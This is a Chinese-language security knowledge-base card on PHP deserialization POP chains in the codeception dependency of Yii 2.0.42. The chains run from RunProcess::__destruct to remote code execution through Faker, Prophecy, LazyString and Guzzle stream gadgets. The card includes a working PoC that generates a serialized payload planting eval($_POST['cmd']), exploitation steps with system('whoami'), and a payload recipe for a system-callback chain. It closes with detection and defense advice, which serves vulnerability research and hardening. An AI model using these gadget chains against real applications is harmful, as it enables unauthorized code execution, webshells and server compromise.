---
id: web-php-deserialization-codeception-runprocess-pop-chains
title: Yii 2.0.42/codeception 依赖反序列化 POP 链：RunProcess::__destruct 入口经 Prophecy/Faker/LazyString/PumpStream 多路 RCE
type: scenario
domain: web
path: web/php/deserialization
technique: codeception-runprocess-destruct-pop-chain
tags:
- php
- deserialization
- pop-chain
- yii
- codeception
- prophecy
- faker
- guzzle
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V892
  verified_at: '2026-11-17T06:26:03+08:00'
  notes: 已对照原文全文与19张图片核对：入口 RunProcess::__destruct→stopProcess（array_reverse(processes)、isRunning/getCommandLine 字符串拼接/stop）、链一 ValidGenerator::__call（call_user_func_array + while(!call_user_func(validator,res))，DefaultGenerator 返回可控 res）、链二 ObjectProphecy::__call/reveal→LazyDouble::getInstance→Doubler::double→createDoubleClass→ClassCreator::create 的 eval($code)、链三 UniqueGenerator serialize(__sleep)→LazyString __toString ($this->value)() 闭包调用、链四 __toString→AppendStream::seek→CachingStream::seek/read→PumpStream::read/pump 的 call_user_func(source,length)，均与图片一致；原文第四条链仅代码跟踪未给 exp，卡片已注明。affected_versions 原填 Yii 2.0.42 系原文项目环境版本、根因 codeception/codeception 依赖且原文未写依赖版本区间，按规则已 --clear。未验证点：未实际搭建 Yii 2.0.42+codeception 环境复跑 exp；链四各层参数控制未复现。
url: /docs/web/php/deserialization/web-php-deserialization-codeception-runprocess-pop-chains/
draft: false
kb_aliases:
- Yii 2.0.42 反序列化
- Codeception RunProcess POP 链
- RunProcess::__destruct 反序列化
- Prophecy Doubler eval 链
- Faker ValidGenerator call_user_func 链
- LazyString __sleep __toString 链
---

## 一句话结论

Yii 2.0.42 项目引入的 `codeception/codeception` 依赖中存在 `Codeception\Extension\RunProcess::__destruct()`，析构时遍历可控的 `$processes` 并对元素调用方法、做字符串拼接，可作为 `unserialize()` 入口；借助依赖内的 `Faker\ValidGenerator`/`UniqueGenerator::__call`、`Faker\DefaultGenerator::__call`、`Prophecy\Prophecy\ObjectProphecy::reveal`、`Prophecy\Doubler\LazyDouble::getInstance`、`Doubler::double`/`createDoubleClass`、`ClassCreator::create` 中的 `eval`、`Symfony\Component\String\LazyString::__toString` 的闭包调用、`GuzzleHttp\Psr7\PumpStream::read`/`pump` 的 `call_user_func`，可构造至少四条从反序列化到任意代码执行的 POP 链。原文特别指出这不是 Yii 本体的漏洞，而是开发者依赖 codeception 带来的风险。

## 原理

- **统一入口**：`RunProcess::__destruct()` 调用 `stopProcess()`，后者执行 `foreach (array_reverse($this->processes) as $process) { if (!$process->isRunning()) continue; $this->output->debug('[RunProcess] Stopping ' . $process->getCommandLine()); $process->stop(); }`。`$processes` 完全由反序列化数据控制：元素对象不存在 `isRunning`/`getCommandLine`/`stop` 方法时会触发 `__call`；`getCommandLine()` 处于字符串连接中，若元素实现 `__toString` 则会触发它。一个入口同时提供 `__call` 与 `__toString` 两条跳板。
- **链一（Faker ValidGenerator）**：`Faker\ValidGenerator::__call($name, $arguments)` 循环执行 `$res = call_user_func_array([$this->generator, $name], $arguments);`，循环条件为 `while (!call_user_func($this->validator, $res))`。把 `$generator` 设为 `Faker\DefaultGenerator`（其 `__call` 直接 `return $this->default;`）使 `$res` 可控，把 `$validator` 设为任意函数名（如 `system`），即可执行 `call_user_func('system', $res)`；`maxRetries` 设小避免无限循环。
- **链二（Prophecy Doubler eval）**：`ObjectProphecy::__call` 中 `$this->revealer->reveal($arguments)` 的结果可控；`ObjectProphecy::reveal()` 调 `$this->lazyDouble->getInstance()`；`LazyDouble::getInstance()` 调 `$this->doubler->double($this->class, $this->interfaces, $this->arguments)`（`class` 需为 `ReflectionClass` 对象、`interfaces` 为 `ReflectionClass` 数组）；`Doubler::double()` 调 `createDoubleClass()`：`$name = $this->namer->name(...)`、`$node = $this->mirror->reflect(...)`、`foreach ($this->patches as $patch) { if ($patch->supports($node)) $patch->apply($node); }`、`$this->creator->create($name, $node)`。把 `namer`/`mirror`/`patches` 元素用 `DefaultGenerator` 包装即可控制 `$name`/`$node` 返回值并让 `supports()` 返回可控值绕过 foreach；`ClassCreator::create()` 中 `$code = $this->generator->generate($classname, $class); return eval($code);`，把 `generator` 设为 `DefaultGenerator('eval($_POST["cmd"]);')` 即让 `eval` 执行可控代码。
- **链三（LazyString 闭包调用）**：`Faker\UniqueGenerator::__call` 与 ValidGenerator 结构类似，但循环条件为 `array_key_exists(serialize($res), $this->uniques[$name])`——`serialize()` 可控对象会触发其 `__sleep()`。用 `Symfony\Component\String\LazyString`（`__sleep()` 调 `$this->_toString()`，`__toString()` 执行 `return $this->value = ($this->value)();`）承载一个经 `Opis\Closure` 序列化的闭包，即可无参调用任意闭包；`$generator` 设为 `DefaultGenerator(LazyString 实例)` 让 `$res` 为该对象。
- **链四（Guzzle 流包装）**：`stopProcess` 中 `'...' . $process->getCommandLine()` 触发对象 `__toString`；`GuzzleHttp\Psr7` 的流类 `__toString` 会 `rewind()` 后 `getContents()`，`rewind` 经 `AppendStream::seek` 遍历 `$streams` 调各流 `rewind`，再进入 `CachingStream::seek/read`（`remoteStream->getSize()/eof()/read()`），最终到 `PumpStream::read` → `pump()` → `call_user_func($this->source, $length)`，`source` 可控即任意函数调用。该链原文只做代码跟踪、未给 exp，参数控制需自行构造。
- 所有链能成立的前提相同：目标应用存在把不可信数据交给 `unserialize()` 的入口，且 `vendor/` 中安装并自动加载了 codeception 及其依赖（Yii 2.0.42 的 `require-dev` 常见；生产环境误装 dev 依赖时尤其危险）。

## 触发条件

- 应用使用 Yii 2.0.42 或在 composer 中引入 `codeception/codeception`，且 `vendor/autoload.php` 会加载这些类（类存在即可，不要求相关类被业务使用）。
- 存在可控的 `unserialize()` 入口（Cookie、参数、缓存、队列等）。
- 依赖版本包含本文涉及的 Prophecy/Faker/Symfony String/Guzzle PSR-7 类；链二要求 PHP 可实例化 `ReflectionClass` 并允许 `eval`（未禁用）。
- 链三依赖 `__sleep` 返回数组的 LazyString 实现（原文 2021 年 PHP 7.x 环境）；PHP 8 下需按实际版本核对魔术方法签名。

## 利用步骤

1. 情报确认：读取目标 `composer.lock`/报错栈/默认页面判断是否使用 Yii 与 codeception，确认存在反序列化入口。
2. 链一：构造 `RunProcess{processes: [ValidGenerator{generator: DefaultGenerator(命令), validator: 'system', maxRetries: 2}]}`，序列化后提交。
3. 链二：按原文思路用 `ObjectProphecy`/`LazyDouble`/`Doubler`/`ClassCreator` 组合，`ClassCreator.generator = DefaultGenerator('eval($_POST["cmd"]);')`；提交后以 `cmd=system('whoami');phpinfo();` 验证（不加 `phpinfo()` 时前面的输出会被异常/报错掩盖）。
4. 链三：用 `Opis\Closure\serialize()` 生成闭包序列化串放入 `LazyString.value`，提交后闭包被执行。
5. 链四：按流包装调用链构造 `PumpStream.source` 为任意函数（原文未提供 exp，需自行补全各层参数）。
6. 授权测试使用无害命令，结束后清理。

## PoC

链二核心结构（字段名对照原文 exp，压缩示意）：

```php
<?php
namespace Codeception\Extension {
  use Prophecy\Prophecy\ObjectProphecy;
  class RunProcess {
    private $processes = [];
    public function __construct() {
      $a = new ObjectProphecy('1');
      $this->processes[] = new ObjectProphecy($a); // 外层 __call -> revealer($a)->reveal()
    }
  }
  echo urlencode(serialize(new RunProcess()));
}
namespace Prophecy\Prophecy {
  use Prophecy\Doubler\LazyDouble;
  class ObjectProphecy {
    private $lazyDouble; private $revealer;
    public function __construct($a) { $this->revealer = $a; $this->lazyDouble = new LazyDouble(); }
  }
}
namespace Prophecy\Doubler {
  class LazyDouble {
    private $doubler; private $class; private $interfaces; private $arguments; private $double = null;
    public function __construct() {
      $this->doubler = new Doubler();
      $this->class = new \ReflectionClass('Exception');
      $this->interfaces[] = new \ReflectionClass('Exception');
      $this->arguments = ['jiang' => 'jiang'];
    }
  }
}
namespace Prophecy\Doubler\Generator\Node { class ClassNode {} }
namespace Prophecy\Doubler {
  use Faker\DefaultGenerator;
  use Prophecy\Doubler\Generator\ClassCreator;
  use Prophecy\Doubler\Generator\Node\ClassNode;
  class Doubler {
    private $namer; private $mirror; private $patches; private $creator;
    public function __construct() {
      $this->namer = new DefaultGenerator('jiang');
      $this->mirror = new DefaultGenerator(new ClassNode());
      $this->patches = [new DefaultGenerator(false)];
      $this->creator = new ClassCreator();
    }
  }
}
namespace Prophecy\Doubler\Generator {
  use Faker\DefaultGenerator;
  class ClassCreator {
    private $generator;
    public function __construct() { $this->generator = new DefaultGenerator('eval($_POST["cmd"]);'); }
  }
}
namespace Faker {
  class DefaultGenerator {
    protected $default;
    public function __construct($default) { $this->default = $default; }
    public function __call($method, $attributes) { return $this->default; }
  }
}
```

链三要点：`RunProcess.processes = [UniqueGenerator]`，`UniqueGenerator.generator = DefaultGenerator(LazyString)`、`UniqueGenerator.maxRetries = 2`；`LazyString.value` 为 `Opis\Closure` 序列化后的闭包（原文闭包为 `phpinfo()`）。链四入口为 `stopProcess` 的字符串连接触发 `__toString`。

## 变体与关联

- 同一入口的多条链可互换载荷：链一最终是 `call_user_func(validator, res)`，链二最终是 `eval($code)`，链三最终是无参闭包调用，链四最终是 `call_user_func(PumpStream.source, length)`。
- `GuzzleHttp\Psr7` 的析构/流相关 gadget 另见 [[web-php-deserialization-guzzle-fnstream-destruct-callable-gadget]]（FnStream `_fn_close`，经 DI 注入而非 unserialize）。
- Yii 对象注入入口类案例见 [[web-php-deserialization-craft-cms-cve-2025-32432-yii-createobject-fnstream]]、[[web-php-deserialization-tongda-oa-yii2-csrf-cookie-batchqueryresult-rce]]。
- 排查思路：`grep -r "__destruct\|__wakeup\|__call\|__toString" vendor/` 结合 composer.lock 定位可链类，是同类框架依赖链的通用方法。

## 检测与防御

- 防御：生产环境不要安装 dev 依赖（composer `--no-dev`），从 vendor 中移除 codeception；避免对不可信数据 `unserialize()`，改用 JSON；必要时使用 `allowed_classes` 白名单。
- 防御：禁用 `eval`/`system` 等危险函数（`disable_functions`，注意可绕过性）；限制应用进程权限；升级依赖并定期 `composer audit`。
- 检测：请求中出现 PHP 序列化格式（`O:`、`a:`、`s:` 及 `__PHP_Incomplete_Class`）的异常参数/Cookie；`vendor` 中存在 codeception/phpunit 等开发依赖；`eval` 或 `call_user_func` 调用栈出现 Prophecy/Faker/Guzzle 内部类。
- 响应：排查反序列化入口与日志，检查 webshell，轮换凭据。
